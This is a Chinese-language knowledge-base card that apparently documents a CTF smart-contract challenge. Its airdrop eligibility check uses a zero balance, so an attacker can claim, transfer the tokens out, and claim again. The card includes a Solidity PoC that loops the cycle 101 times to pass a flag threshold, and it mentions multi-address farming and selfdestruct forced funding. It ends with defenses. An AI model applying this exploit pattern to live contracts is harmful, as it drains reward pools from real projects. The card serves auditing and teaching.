---
id: blockchain-solidity-airdrop-balance-zero-repeat-claim
title: 空投资格用余额为 0 判断：转账清零后同一地址反复领取，循环 101 次攒够判定阈值
type: scenario
domain: blockchain
path: blockchain/solidity
technique: balance-reset-repeat-airdrop-claim
tags:
- blockchain
- solidity
- evm
- ctf
- airdrop
- business-logic
- repeat-claim
- balance-check
cve: []
severity: medium
confidence: high
status: verified
created: '2026-11-18'
updated: '2026-11-18'
verification:
  verified_by: verifier-V950
  verified_at: '2026-11-18T04:31:28+08:00'
  notes: 已对照原文与 8 张截图核对：gether 以 balances[msg.sender]==0 判资格、Transfer 全额转出清零、循环 101 次累计 1,010,000,000 后 ObtainFlag 触发 sendflag(zxc,000)，链已打通并复现于 Ropsten；修正 PoC 注释，明确收集地址即 Claimer 合约地址。原文为 CTF 题，无受影响版本区间，未设置 affected_versions。
url: /docs/blockchain/solidity/blockchain-solidity-airdrop-balance-zero-repeat-claim/
draft: false
kb_aliases:
- 智能合约薅羊毛
- airdrop farming
- 空投重复领取
- 余额归零重新领空投
- gether Transfer 循环刷余额
---

## 一句话结论

合约用 `balances[msg.sender] == 0` 作为空投/奖励的领取资格，而转账函数允许把余额全额转出使调用者余额回到 0，于是同一地址可以"领取→转走→再领取"无限循环重复薅取；攻击合约在一次交易内循环调用即可把余额快速堆到最终判定阈值，越过检查触发 flag 事件。

## 原理

- 领取函数只检查"当前余额为 0"：

```
function gether() public {
    require(balances[msg.sender] == 0);
    balances[msg.sender] += 10000000;
}
```

  它把"是否已领取过"错误地绑定到**可被调用者主动改变的当前余额**上，而不是独立的已领取标记（mapping/bitmap）或一次性凭证。
- 转账函数不限制转出对象、也不保留最小余额：

```
function Transfer(address to, uint bur) public {
    require(bur == balances[msg.sender]);
    balances[to] += bur;
    balances[msg.sender] -= bur;
}
```

  调用者把全部余额转给收集地址后，自己的余额重新变成 0，再次满足领取函数的 `require`。
- 因此"余额 == 0 ⇒ 未领取过"这一隐含假设不成立：余额是可变状态，攻击者每次领完立刻清零即可反复领取。最终判定函数要求余额 ≥ 1,000,000,000，而单次空投只有 10,000,000，正常用户只能领一次，攻击者循环 101 次即可达标。
- 这是典型的业务逻辑缺陷/空投刷量（airdrop farming）：资格判定条件与用户可操纵状态耦合，且缺少每地址领取次数、冷却时间或总量上限。

## 触发条件

- 奖励/空投函数用"当前余额/持有量等于某值（如 0）"来判断领取资格。
- 存在用户可主动把该被检查状态清零的入口（全额转账、withdraw、burn 等），且没有冷却、次数上限或身份绑定。
- 领取与清零之间没有其他约束（如领取后锁定期、同区块限制、按地址记录 claimed）。
- 真实场景表现：攻击者循环"领取-转出"，或多地址各自领取后归集到一个地址，突破总量/阈值限制或掏空奖励池。

## 利用步骤

1. 观察目标的领取函数（如 `gether()`）与转账函数（如 `Transfer(to, amount)`），确认资格条件是余额为 0 且转账可把余额清零。
2. 部署攻击合约，在 `farm(len)` 中循环 `len` 次：`target.gether()` 领取 → `target.Transfer(收集地址, 单次额度)` 清零。
3. 循环完成后收集地址余额 = 单次额度 × len；用另一个合约以收集地址身份调用最终判定/兑换入口（如 `ObtainFlag()`），越过 `balances >= 阈值` 检查。
4. 若目标合约初始没有资金而领取逻辑依赖 `address(this).balance`，可先用 `selfdestruct` 强制转入 ETH 作为启动资金（强制打款手法另见相关卡片）。

## PoC

```solidity
// 目标合约风格 pragma solidity ^0.4.24
interface ITarget {
    function gether() external;
    function Transfer(address to, uint256 amount) external;
    function ObtainFlag(string email, string md5) external;
}

contract Farmer {
    ITarget target = ITarget(TARGET_ADDR);
    address collector = COLLECTOR_ADDR;   // 收集地址即 Claimer 合约部署地址

    // 一次交易内反复"领取→清零"
    function farm(uint256 times) external {
        for (uint256 i = 0; i < times; i++) {
            target.gether();                        // 余额为 0，领取 10,000,000
            target.Transfer(collector, 10000000);   // 全额转走，余额回到 0
        }
    }
}

contract Claimer {
    ITarget target = ITarget(TARGET_ADDR);
    function claim() external {
        target.ObtainFlag("zxc", "000");  // Claimer 自身（收集地址）余额达标后，以合约身份触发事件
    }
}
```

调用 `farm(101)` 使收集地址累计 1,010,000,000，随后 `claim()` 触发判定事件。

## 变体与关联

- 多地址变体：不循环，批量创建地址各领一次后归集到固定地址，规避单地址循环可能引入的地址级风控。
- 同类模式：以"质押份额为 0""锁仓解锁后余额归零""未持有某 NFT"为资格条件的领取/折扣/投票入口，只要资格状态可被用户主动重置，都可重复获利。
- 与强制打款关联：目标合约余额不足以支付奖励时，可先用 `selfdestruct` 强制转入 ETH 保证领取循环可执行（参见 selfdestruct 强制转账相关卡片）。
- 与整数溢出/重入的区别：本场景不依赖算术回绕或回调，纯业务逻辑错误。

## 检测与防御

- 用独立的 `mapping(address => bool) claimed`、次数计数器或时间窗口记录领取资格，不要用可变余额作为"是否已领"的代理。
- 领取后写入状态标记，且与转账/提现逻辑解耦；对领取加冷却（每地址每区块/每 N 天一次）与总量上限。
- 对同交易内重复领取做限制（如 `require(block.number > lastClaim[msg.sender])`），或将领取资格绑定到快照（Merkle root、历史区块余额）。
- 审计关注点：`require(balances[msg.sender] == 0)`、`require(stakedAmount == 0)` 这类"用当前状态代表历史状态"的条件，以及所有能无限制地把该状态清零的入口。
